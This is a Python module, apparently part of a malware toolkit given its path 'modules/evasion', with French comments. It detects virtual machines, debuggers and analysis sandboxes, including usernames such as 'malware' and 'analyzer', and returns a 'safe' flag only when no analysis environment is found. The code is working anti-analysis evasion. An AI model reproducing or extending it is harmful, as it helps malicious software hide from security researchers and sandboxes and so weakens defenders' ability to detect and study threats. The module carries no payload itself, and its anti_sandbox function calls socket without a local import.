#!/usr/bin/env python3
# modules/evasion/anti_vm.py - Détection d'environnements d'analyse

import platform
import os
import sys
import subprocess
import time

class AntiVM:
    """Détection des machines virtuelles et débogueurs"""
    
    @staticmethod
    def detect_vm():
        """Détecter si on est dans une machine virtuelle"""
        checks = []
        system = platform.system().lower()
        
        # 1. Vérification des drivers VM
        vm_drivers = {
            'vbox': 'VirtualBox',
            'vmware': 'VMware',
            'qemu': 'QEMU',
            'xen': 'Xen',
            'kvm': 'KVM',
            'hyperv': 'Hyper-V'
        }
        
        if system == 'linux':
            # Vérifier /proc/cpuinfo
            try:
                with open('/proc/cpuinfo', 'r') as f:
                    cpuinfo = f.read().lower()
                    for driver in vm_drivers:
                        if driver in cpuinfo:
                            checks.append(('Linux CPU', driver))
            except:
                pass
                
            # Vérifier les modules kernel
            try:
                modules = subprocess.check_output('lsmod', shell=True).decode().lower()
                for driver in vm_drivers:
                    if driver in modules:
                        checks.append(('Linux modules', driver))
            except:
                pass
                
        elif system == 'windows':
            # Vérifier les services Windows
            try:
                services = subprocess.check_output('sc query', shell=True).decode().lower()
                for driver in vm_drivers:
                    if driver in services:
                        checks.append(('Windows services', driver))
            except:
                pass
                
            # Vérifier les processus
            try:
                processes = subprocess.check_output('tasklist', shell=True).decode().lower()
                vm_processes = ['vboxservice', 'vboxguest', 'vmwaretray', 'vmwareservice']
                for proc in vm_processes:
                    if proc in processes:
                        checks.append(('Windows processes', proc))
            except:
                pass
                
        # 2. Vérification des ports VM
        vm_ports = {
            5900: 'VNC',
            5901: 'VNC',
            902: 'VMware',
            8080: 'VirtualBox',
            3283: 'VirtualBox'
        }
        
        try:
            import socket
            for port, name in vm_ports.items():
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                if sock.connect_ex(('127.0.0.1', port)) == 0:
                    checks.append(('VM Port', f'{name}:{port}'))
                sock.close()
        except:
            pass
            
        # 3. Vérification de la RAM (les VMs ont souvent peu de RAM)
        try:
            import psutil
            mem = psutil.virtual_memory()
            if mem.total < 2 * 1024 * 1024 * 1024:  # Moins de 2GB
                checks.append(('RAM', 'Low memory (<2GB)'))
        except:
            pass
            
        # 4. Vérification du nombre de CPUs
        try:
            cpu_count = os.cpu_count()
            if cpu_count and cpu_count < 2:
                checks.append(('CPU', f'Only {cpu_count} cores'))
        except:
            pass
            
        return checks
    
    @staticmethod
    def anti_debug():
        """Détection de débogueur"""
        debug_detected = []
        
        # 1. Vérifier si un débogueur Python est attaché
        if sys.gettrace() is not None:
            debug_detected.append('Python trace')
            
        # 2. Windows : IsDebuggerPresent
        if platform.system() == 'Windows':
            try:
                import ctypes
                if ctypes.windll.kernel32.IsDebuggerPresent():
                    debug_detected.append('Windows IsDebuggerPresent')
            except:
                pass
                
            # 3. Vérifier le temps d'exécution (les débogueurs ralentissent)
            start = time.time()
            for i in range(1000000):
                pass
            duration = time.time() - start
            if duration > 0.1:  # Trop lent, probablement débogué
                debug_detected.append('Timing check')
                
        # 4. Linux : vérifier ptrace
        if platform.system() == 'Linux':
            try:
                with open('/proc/self/status', 'r') as f:
                    for line in f:
                        if line.startswith('TracerPid:'):
                            tracer_pid = int(line.split(':')[1].strip())
                            if tracer_pid != 0:
                                debug_detected.append(f'Ptrace detected (PID {tracer_pid})')
                            break
            except:
                pass
                
        return debug_detected
    
    @staticmethod
    def anti_sandbox():
        """Détection de sandbox"""
        sandbox_detected = []
        
        # Vérifier les chemins typiques de sandbox
        sandbox_paths = [
            '/mnt/c/',
            'C:\\Program Files\\Sandboxie',
            '/sandbox/',
            '/home/sandbox/'
        ]
        
        for path in sandbox_paths:
            if os.path.exists(path):
                sandbox_detected.append(f'Sandbox path: {path}')
                
        # Vérifier le nom d'utilisateur
        import getpass
        username = getpass.getuser().lower()
        sandbox_users = ['sandbox', 'malware', 'test', 'analyzer', 'sample']
        if username in sandbox_users:
            sandbox_detected.append(f'Sandbox username: {username}')
            
        # Vérifier le nom d'hôte
        hostname = socket.gethostname().lower()
        sandbox_hosts = ['sandbox', 'malware', 'analysis', 'sample', 'vm']
        if any(s in hostname for s in sandbox_hosts):
            sandbox_detected.append(f'Sandbox hostname: {hostname}')
            
        return sandbox_detected
    
    @staticmethod
    def is_safe_environment():
        """Vérifier si l'environnement est sûr pour l'exécution"""
        vm_checks = AntiVM.detect_vm()
        debug_checks = AntiVM.anti_debug()
        sandbox_checks = AntiVM.anti_sandbox()
        
        return {
            'is_vm': len(vm_checks) > 0,
            'is_debugged': len(debug_checks) > 0,
            'is_sandbox': len(sandbox_checks) > 0,
            'vm_details': vm_checks,
            'debug_details': debug_checks,
            'sandbox_details': sandbox_checks,
            'safe': len(vm_checks) == 0 and len(debug_checks) == 0 and len(sandbox_checks) == 0
        }
